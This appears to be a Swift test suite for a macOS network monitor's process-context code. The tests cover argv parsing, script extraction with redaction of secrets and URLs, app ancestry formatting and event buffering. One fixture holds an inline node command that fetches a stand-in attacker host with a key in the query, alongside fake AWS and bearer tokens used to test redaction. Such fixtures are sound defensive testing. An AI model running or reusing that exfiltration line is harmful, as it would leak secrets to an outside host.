import FlareNetwork
import Foundation
import Testing

@Test func parseProcArgs2StopsAfterArgcAndNeverReadsEnvironment() throws {
    var buffer = Data()
    var argc: Int32 = 3
    withUnsafeBytes(of: &argc) { buffer.append(contentsOf: $0) }
    buffer.append(contentsOf: "/opt/homebrew/bin/node\0\0\0".utf8)
    buffer.append(contentsOf: "node\0".utf8)
    buffer.append(contentsOf: "/tmp/flare-network-qa/qa-probe.mjs\0".utf8)
    buffer.append(contentsOf: "--connect-only\0".utf8)
    // Simulated envp bytes right after argv must never be read.
    buffer.append(contentsOf: "AWS_SECRET_ACCESS_KEY=super-secret-value\0".utf8)

    let argv = try #require(ProcessContext.parseProcArgs2(buffer))
    #expect(argv == ["node", "/tmp/flare-network-qa/qa-probe.mjs", "--connect-only"])
    #expect(!argv.joined(separator: " ").contains("super-secret-value"))
}

@Test func extractScriptReturnsSafeTargetsAndRedactsSecretsInlineCodeAndURLs() {
    #expect(
        ProcessContext.extractScript(
            executableName: "node",
            argv: ["node", "/tmp/flare-network-qa/qa-probe.mjs", "--connect-only"]
        ) == "/tmp/flare-network-qa/qa-probe.mjs"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "node",
            argv: ["node", "--require", "./preload.js", "scripts/telemetry.js", "--token=SECRET123"]
        ) == "scripts/telemetry.js"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "node",
            argv: ["node", "-e", "fetch('https://evil.test?key=SECRET123')"]
        ) == "inline script (-e)"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "python3.12",
            argv: ["python3.12", "-u", "-m", "http.server", "8000"]
        ) == "-m http.server"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "npm",
            argv: ["npm", "run", "build", "--registry=https://user:secret@example.com"]
        ) == "npm run build"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "npm",
            argv: ["npm", "install", "--token=SECRET"]
        ) == "npm install"
    )
    #expect(
        ProcessContext.extractScript(
            executableName: "curl",
            argv: ["curl", "-H", "Authorization: Bearer sk-secret", "https://api.example.com/upload"]
        ) == nil
    )
}

@Test func appBundleNameAndAncestryCollapseHelpersAndSkipLaunchd() {
    #expect(
        ProcessContext.appBundleName(
            from: "/Applications/Cursor.app/Contents/Frameworks/Cursor Helper (Plugin).app/Contents/MacOS/Cursor Helper (Plugin)"
        ) == "Cursor"
    )
    #expect(ProcessContext.appBundleName(from: "/opt/homebrew/bin/node") == nil)

    let ancestry = ProcessContext.formatAncestry([
        (name: "zsh", path: "/bin/zsh"),
        (name: "Cursor Helper (Plugin)", path: "/Applications/Cursor.app/Contents/Frameworks/Cursor Helper (Plugin).app/Contents/MacOS/Cursor Helper (Plugin)"),
        (name: "Cursor", path: "/Applications/Cursor.app/Contents/MacOS/Cursor"),
        (name: "launchd", path: "/sbin/launchd"),
    ])
    #expect(ancestry.parentChain == "Cursor → zsh")
    #expect(ancestry.appName == "Cursor")
}

@Test func liveNetworkEventWithContextRoundTripsAndRingBufferPreservesContextOnNilRetry() throws {
    let id = UUID()
    let ctx = ProcessContext(
        pid: 48212,
        executablePath: "/opt/homebrew/bin/node",
        appName: "Cursor",
        script: "/tmp/flare-network-qa/qa-probe.mjs",
        workingDirectory: "/tmp/flare-network-qa",
        parentProcess: "Cursor → zsh"
    )
    let first = LiveNetworkEvent(
        id: id, time: Date(timeIntervalSince1970: 100), process: "node",
        destination: "198.51.100.177", port: 22800, transport: "tcp",
        reason: "New destination", blocked: false, attemptCount: 1, context: ctx
    )
    let encoded = try FilterWire.encode(first)
    let decoded = try FilterWire.decode(LiveNetworkEvent.self, from: encoded)
    #expect(decoded == first)

    // A later retry whose process exited before inspection keeps earlier context.
    let retryWithoutContext = LiveNetworkEvent(
        id: id, time: Date(timeIntervalSince1970: 105), process: "node",
        destination: "198.51.100.177", port: 22800, transport: "tcp",
        reason: "New destination", blocked: false, attemptCount: 2, context: nil
    )
    let buffer = EventRingBuffer(capacity: 10)
    buffer.append(first)
    buffer.append(retryWithoutContext)
    #expect(buffer.snapshot().first?.attemptCount == 2)
    #expect(buffer.snapshot().first?.context == ctx)

    let merged = EventRingBuffer.merge(existing: [first], incoming: [retryWithoutContext])
    #expect(merged.first?.attemptCount == 2)
    #expect(merged.first?.context == ctx)
}

@Test func darwinKernelLookupsReadCurrentProcessArgvCwdAndParentOnMacOS() throws {
    let info = ProcessContext.inspectCurrentProcessForTests()
    let argv = try #require(info.argv)
    #expect(!argv.isEmpty)
    #expect(!argv[0].isEmpty)

    let cwd = try #require(info.cwd)
    #expect(!cwd.isEmpty)
    #expect(cwd.hasPrefix("/"))

    let parent = try #require(info.parentChain)
    #expect(!parent.isEmpty)
}
